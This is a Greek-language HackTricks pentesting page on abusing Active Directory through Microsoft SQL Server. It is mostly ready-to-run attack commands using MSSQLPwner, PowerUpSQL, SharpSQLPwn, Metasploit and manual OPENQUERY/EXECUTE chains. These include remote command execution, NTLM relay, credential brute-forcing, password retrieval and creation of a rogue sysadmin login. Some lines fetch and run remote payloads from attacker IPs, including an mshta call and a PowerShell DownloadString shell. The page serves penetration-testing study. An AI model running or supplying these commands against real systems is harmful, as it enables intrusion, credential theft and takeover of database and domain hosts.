# <span class="translation-source-anchor" id="mssql-ad-abuse"></span>Κατάχρηση AD μέσω MSSQL

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="mssql-enumeration--discovery"></span>**Απαρίθμηση / Εντοπισμός MSSQL**

### Python

Το εργαλείο [MSSQLPwner](https://github.com/ScorpionesLabs/MSSqlPwner) βασίζεται στο Impacket. Υποστηρίζει έλεγχο ταυτότητας με εισιτήρια Kerberos και επιθέσεις μέσω αλυσίδων συνδεδεμένων διακομιστών.<sup>[[1]](#references)</sup>

<figure><img src="https://raw.githubusercontent.com/ScorpionesLabs/MSSqlPwner/main/assets/interractive.png"></figure>
  
```shell
# Interactive mode
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth interactive

# Interactive mode with 2 depth level of impersonations

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -max-impersonation-depth 2 interactive

# Executing custom assembly on the current server with windows authentication and executing hostname command

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth custom-asm hostname

# Executing custom assembly on the current server with windows authentication and executing hostname command on the SRV01 linked server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 custom-asm hostname

# Executing the hostname command using stored procedures on the linked SRV01 server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 exec hostname

# Executing the hostname command using stored procedures on the linked SRV01 server with sp_oacreate method

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 exec "cmd /c mshta http://192.168.45.250/malicious.hta" -command-execution-method sp_oacreate

# Issuing NTLM relay attack on the SRV01 server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on chain ID 2e9a3696-d8c2-4edd-9bcc-2908414eeb25

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -chain-id 2e9a3696-d8c2-4edd-9bcc-2908414eeb25 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on the local server with custom command

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth ntlm-relay 192.168.45.250

# Executing direct query

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth direct-query "SELECT CURRENT_USER"

# Retrieving password from the linked server DC01

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-server DC01 retrive-password

# Execute code using custom assembly on the linked server DC01

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-server DC01 inject-custom-asm SqlInject.dll

# Bruteforce using tickets, hashes, and passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt -hl hashes.txt -pl passwords.txt

# Bruteforce using hashes, and passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt -pl passwords.txt

# Bruteforce using tickets against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt

# Bruteforce using passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -pl passwords.txt

# Bruteforce using hashes against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt

```

### <span class="translation-source-anchor" id="enumerating-from-the-network-without-domain-session"></span>Απαρίθμηση από το δίκτυο χωρίς συνεδρία τομέα

```

# Interactive mode

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth interactive

```

---
### PowerShell

Η μονάδα PowerShell [PowerUpSQL](https://github.com/NetSPI/PowerUpSQL) παρέχει λειτουργίες εντοπισμού, ελέγχου και εκμετάλλευσης για περιβάλλοντα SQL Server.<sup>[[2]](#references)</sup>

```bash
Import-Module .\PowerupSQL.psd1
```

### <span class="translation-source-anchor" id="enumerating-from-the-network-without-domain-session-1"></span>Απαρίθμηση από το δίκτυο χωρίς συνεδρία τομέα

```bash
# Get local MSSQL instance (if any)
Get-SQLInstanceLocal
Get-SQLInstanceLocal | Get-SQLServerInfo

#If you don't have an AD account, you can try to find MSSQL instances by scanning via UDP
#First, you will need a list of hosts to scan
Get-Content c:\temp\computers.txt | Get-SQLInstanceScanUDP –Verbose –Threads 10

#If you have some valid credentials and you have discovered valid MSSQL hosts you can try to login into them
#The discovered MSSQL servers must be on the file: C:\temp\instances.txt
Get-SQLInstanceFile -FilePath C:\temp\instances.txt | Get-SQLConnectionTest -Verbose -Username test -Password test
```

### <span class="translation-source-anchor" id="enumerating-from-inside-the-domain"></span>Απαρίθμηση από το εσωτερικό του τομέα

```bash
# Get local MSSQL instance (if any)
Get-SQLInstanceLocal
Get-SQLInstanceLocal | Get-SQLServerInfo

#Get info about valid MSQL instances running in domain
#This looks for SPNs that starts with MSSQL (not always is a MSSQL running instance)
Get-SQLInstanceDomain | Get-SQLServerinfo -Verbose

# Try dictionary attack to login
Invoke-SQLAuditWeakLoginPw

# Search SPNs of common software and try the default creds
Get-SQLServerDefaultLoginPw 

#Test connections with each one
Get-SQLInstanceDomain | Get-SQLConnectionTestThreaded -verbose

#Try to connect and obtain info from each MSSQL server (also useful to check connectivity)
Get-SQLInstanceDomain | Get-SQLServerInfo -Verbose

# Get DBs, test connections and get info in one line
Get-SQLInstanceDomain | Get-SQLConnectionTest | ? { $_.Status -eq "Accessible" } | Get-SQLServerInfo
```

## <span class="translation-source-anchor" id="mssql-basic-abuse"></span>Βασική κατάχρηση MSSQL

### <span class="translation-source-anchor" id="access-db"></span>Πρόσβαση στη βάση δεδομένων

```bash
# List databases
Get-SQLInstanceDomain | Get-SQLDatabase

# List tables in a DB you can read
Get-SQLInstanceDomain | Get-SQLTable -DatabaseName DBName

# List columns in a table
Get-SQLInstanceDomain | Get-SQLColumn -DatabaseName DBName -TableName TableName

# Get some sample data from a column in a table (columns username & password in the example)
Get-SQLInstanceDomain | Get-SQLColumnSampleData -Keywords "username,password" -Verbose -SampleSize 10

#Perform a SQL query
Get-SQLQuery -Instance "sql.domain.io,1433" -Query "select @@servername"

#Dump an instance (a lot of CSVs are generated in the current directory)
Invoke-SQLDumpInfo -Verbose -Instance "dcorp-mssql"

# Search keywords in columns trying to access the MSSQL DBs
## This won't use trusted SQL links
Get-SQLInstanceDomain | Get-SQLConnectionTest | ? { $_.Status -eq "Accessible" } | Get-SQLColumnSampleDataThreaded -Keywords "password" -SampleSize 5 | select instance, database, column, sample | ft -autosize
```

### <span class="translation-source-anchor" id="mssql-rce"></span>Απομακρυσμένη εκτέλεση κώδικα μέσω MSSQL

Ενδέχεται επίσης να είναι δυνατή η **εκτέλεση εντολών** στον κεντρικό υπολογιστή MSSQL μέσω του `xp_cmdshell`.<sup>[[5]](#references)</sup>

```bash
Invoke-SQLOSCmd -Instance "srv.sub.domain.local,1433" -Command "whoami" -RawResults
# Invoke-SQLOSCmd automatically checks if xp_cmdshell is enable and enables it if necessary
```

Δείτε στη σελίδα που αναφέρεται στην **επόμενη ενότητα πώς να το κάνετε χειροκίνητα.**

### <span class="translation-source-anchor" id="mssql-basic-hacking-tricks"></span>Βασικές τεχνικές παραβίασης MSSQL


{{#ref}}
../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/
{{#endref}}

## <span class="translation-source-anchor" id="mssql-trusted-links"></span>Αξιόπιστες συνδέσεις MSSQL

Αν μια παρουσία MSSQL εμπιστεύεται μια άλλη μέσω ρύθμισης συνδεδεμένου διακομιστή, ένας χρήστης με επαρκή δικαιώματα μπορεί να **χρησιμοποιήσει αυτή τη σχέση εμπιστοσύνης για να εκτελέσει ερωτήματα στην άλλη παρουσία**. Αυτές οι συνδέσεις μπορούν να σχηματίσουν αλυσίδες, οδηγώντας ενδεχομένως σε έναν εσφαλμένα διαμορφωμένο διακομιστή στον οποίο ο χρήστης μπορεί να εκτελέσει εντολές.<sup>[[3]](#references)</sup>

**Οι συνδέσεις μεταξύ βάσεων δεδομένων λειτουργούν ακόμη και μέσω σχέσεων εμπιστοσύνης μεταξύ δασών.**

### <span class="translation-source-anchor" id="powershell-abuse"></span>Κατάχρηση μέσω PowerShell

```bash
#Look for MSSQL links from an accessible instance
Get-SQLServerLink -Instance dcorp-mssql -Verbose #Check for DatabaseLinkId > 0

#Crawl trusted links, starting from the given one (the user being used by the MSSQL instance is also specified)
Get-SQLServerLinkCrawl -Instance mssql-srv.domain.local -Verbose

#If you are sysadmin in some trusted link you can enable xp_cmdshell with:
Get-SQLServerLinkCrawl -instance "<INSTANCE1>" -verbose -Query 'EXECUTE(''sp_configure ''''xp_cmdshell'''',1;reconfigure;'') AT "<INSTANCE2>"'

#Execute a query in all linked instances (try to execute commands), output should be in CustomQuery field
Get-SQLServerLinkCrawl -Instance mssql-srv.domain.local -Query "exec master..xp_cmdshell 'whoami'"

#Obtain a shell
Get-SQLServerLinkCrawl -Instance dcorp-mssql  -Query 'exec master..xp_cmdshell "powershell iex (New-Object Net.WebClient).DownloadString(''http://172.16.100.114:8080/pc.ps1'')"'

#Check for possible vulnerabilities on an instance where you have access
Invoke-SQLAudit -Verbose -Instance "dcorp-mssql.dollarcorp.moneycorp.local"

#Try to escalate privileges on an instance
Invoke-SQLEscalatePriv –Verbose –Instance "SQLServer1\Instance1"

#Manual trusted-link query
Get-SQLQuery -Instance "sql.domain.io,1433" -Query "select * from openquery(""sql2.domain.io"", 'select * from information_schema.tables')"
## Enable xp_cmdshell and check it
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'SELECT * FROM OPENQUERY("sql2.domain.io", ''SELECT * FROM sys.configurations WHERE name = ''''xp_cmdshell'''''');'
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'EXEC(''sp_configure ''''show advanced options'''', 1; reconfigure;'') AT [sql.rto.external]'
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'EXEC(''sp_configure ''''xp_cmdshell'''', 1; reconfigure;'') AT [sql.rto.external]'
## If you see the results of @@selectname, it worked
Get-SQLQuery -Instance "sql.rto.local,1433" -Query 'SELECT * FROM OPENQUERY("sql.rto.external", ''select @@servername; exec xp_cmdshell ''''powershell whoami'''''');'
```

Ένα άλλο εργαλείο που μπορεί να χρησιμοποιηθεί είναι το [**SharpSQLPwn**](https://github.com/lefayjey/SharpSQLPwn):<sup>[[6]](#references)</sup>

```bash
SharpSQLPwn.exe /modules:LIC /linkedsql:<fqdn of SQL to exeecute cmd in> /cmd:whoami /impuser:sa
# Cobalt Strike
inject-assembly 4704 ../SharpCollection/SharpSQLPwn.exe /modules:LIC /linkedsql:<fqdn of SQL to exeecute cmd in> /cmd:whoami /impuser:sa
```

### Metasploit

Μπορείτε εύκολα να ελέγξετε για αξιόπιστες συνδέσεις χρησιμοποιώντας το Metasploit.

```bash
#Set username, password, windows auth (if using AD), IP...
msf> use exploit/windows/mssql/mssql_linkcrawler
[msf> set DEPLOY true] #Set DEPLOY to true if you want to abuse the privileges to obtain a meterpreter session
```

Το Metasploit επιχειρεί να εκμεταλλευτεί μόνο τη συνάρτηση `OPENQUERY()`. Αν αποτύχει η εκτέλεση εντολών μέσω της `OPENQUERY()`, δοκιμάστε **χειροκίνητα** τη μέθοδο `EXECUTE`, όπως περιγράφεται παρακάτω.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="manual---openquery"></span>Εγχειρίδιο - Openquery()

Από το **Linux** μπορείτε να αποκτήσετε ένα κέλυφος κονσόλας MSSQL με τα **sqsh** και **mssqlclient.py.**

Από τα **Windows**, μπορείτε επίσης να βρείτε τους συνδέσμους και να εκτελέσετε εντολές χειροκίνητα χρησιμοποιώντας έναν **πελάτη MSSQL, όπως το** [**HeidiSQL**](https://www.heidisql.com).<sup>[[7]](#references)</sup>

_Σύνδεση με χρήση ελέγχου ταυτότητας των Windows:_

![Metasploit - Εγχειρίδιο - Openquery(): Σύνδεση με χρήση ελέγχου ταυτότητας των Windows](<../../images/image (808).png>)

#### <span class="translation-source-anchor" id="find-trustable-links"></span>Εύρεση αξιόπιστων συνδέσμων

```sql
select * from master..sysservers;
EXEC sp_linkedservers;
```

![Εγχειρίδιο - Openquery() - Εύρεση αξιόπιστων συνδέσμων: EXEC sp linkedservers;](<../../images/image (716).png>)

#### <span class="translation-source-anchor" id="execute-queries-in-trustable-link"></span>Εκτέλεση ερωτημάτων σε αξιόπιστο σύνδεσμο

Εκτελέστε ερωτήματα μέσω του συνδέσμου (παράδειγμα: βρείτε περισσότερους συνδέσμους στη νέα προσβάσιμη παρουσία):

```sql
select * from openquery("dcorp-sql1", 'select * from master..sysservers')
```

> [!WARNING]
> Ελέγξτε πού χρησιμοποιούνται διπλά και μονά εισαγωγικά· είναι σημαντικό να χρησιμοποιούνται με αυτόν τον τρόπο.

![Εύρεση αξιόπιστων συνδέσμων - Εκτέλεση ερωτημάτων σε αξιόπιστο σύνδεσμο: Ελέγξτε πού χρησιμοποιούνται διπλά και μονά εισαγωγικά· είναι σημαντικό να χρησιμοποιούνται με αυτόν τον τρόπο](<../../images/image (643).png>)

Μπορείτε να συνεχίσετε να διασχίζετε χειροκίνητα αυτές τις αλυσίδες αξιόπιστων συνδέσμων.

```sql
# First level RCE
SELECT * FROM OPENQUERY("<computer>", 'select @@servername; exec xp_cmdshell ''powershell -w hidden -enc blah''')

# Second level RCE
SELECT * FROM OPENQUERY("<computer1>", 'select * from openquery("<computer2>", ''select @@servername; exec xp_cmdshell ''''powershell -enc blah'''''')')
```

Αν δεν μπορείτε να εκτελέσετε ενέργειες όπως `exec xp_cmdshell` μέσω του `OPENQUERY()`, δοκιμάστε τη μέθοδο `EXECUTE`.

### <span class="translation-source-anchor" id="manual---execute"></span>Εγχειρίδιο - EXECUTE

Μπορείτε επίσης να εκμεταλλευτείτε αξιόπιστους συνδέσμους χρησιμοποιώντας το `EXECUTE`:

```bash
#Create user and give admin privileges
EXECUTE('EXECUTE(''CREATE LOGIN hacker WITH PASSWORD = ''''P@ssword123.'''' '') AT "DOMINIO\SERVER1"') AT "DOMINIO\SERVER2"
EXECUTE('EXECUTE(''sp_addsrvrolemember ''''hacker'''' , ''''sysadmin'''' '') AT "DOMINIO\SERVER1"') AT "DOMINIO\SERVER2"
```

## <span class="translation-source-anchor" id="local-privilege-escalation"></span>Τοπική κλιμάκωση προνομίων

Ο **λογαριασμός υπηρεσίας MSSQL** διαθέτει συχνά το δικαίωμα χρήστη **`SeImpersonatePrivilege`** , το οποίο επιτρέπει στον λογαριασμό να υποδύεται έναν πελάτη μετά τον έλεγχο ταυτότητας.

Μια στρατηγική που έχουν επινοήσει πολλοί συγγραφείς είναι να αναγκάσουν μια υπηρεσία SYSTEM να πραγματοποιήσει έλεγχο ταυτότητας σε μια κακόβουλη υπηρεσία ή σε μια υπηρεσία man-in-the-middle που δημιουργεί ο εισβολέας. Αυτή η κακόβουλη υπηρεσία μπορεί στη συνέχεια να υποδυθεί την υπηρεσία SYSTEM ενώ εκείνη προσπαθεί να πραγματοποιήσει έλεγχο ταυτότητας.

Το [SweetPotato](https://github.com/CCob/SweetPotato) συγκεντρώνει αρκετές από αυτές τις τεχνικές και μπορεί να εκτελεστεί μέσω της εντολής `execute-assembly` του Beacon.<sup>[[8]](#references)</sup>



### <span class="translation-source-anchor" id="sccm-management-point-ntlm-relay-osd-secret-extraction"></span>Αναμετάδοση NTLM από σημείο διαχείρισης SCCM (εξαγωγή μυστικών OSD)
Δείτε πώς μπορούν να αξιοποιηθούν οι προεπιλεγμένοι ρόλοι SQL των **σημείων διαχείρισης** του SCCM για την εξαγωγή του λογαριασμού πρόσβασης δικτύου και των μυστικών της ακολουθίας εργασιών απευθείας από τη βάση δεδομένων της τοποθεσίας:

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [ScorpionesLabs – MSSqlPwner](https://github.com/ScorpionesLabs/MSSqlPwner)
- [2] [NetSPI – PowerUpSQL](https://github.com/NetSPI/PowerUpSQL)
- [3] [Microsoft Learn – Συνδεδεμένοι διακομιστές (Μηχανή βάσης δεδομένων)](https://learn.microsoft.com/en-us/sql/relational-databases/linked-servers/linked-servers-database-engine?view=sql-server-ver17)
- [4] [Μάθετε από τη Microsoft – OPENQUERY](https://learn.microsoft.com/en-us/sql/t-sql/functions/openquery-transact-sql?view=sql-server-ver17)
- [5] [Microsoft Learn – επιλογή ρύθμισης διακομιστή xp_cmdshell](https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/xp-cmdshell-server-configuration-option?view=sql-server-ver17)
- [6] [lefayjey – SharpSQLPwn](https://github.com/lefayjey/SharpSQLPwn)
- [7] [HeidiSQL](https://www.heidisql.com)
- [8] [CCob – SweetPotato](https://github.com/CCob/SweetPotato)

{{#include ../../banners/hacktricks-training.md}}
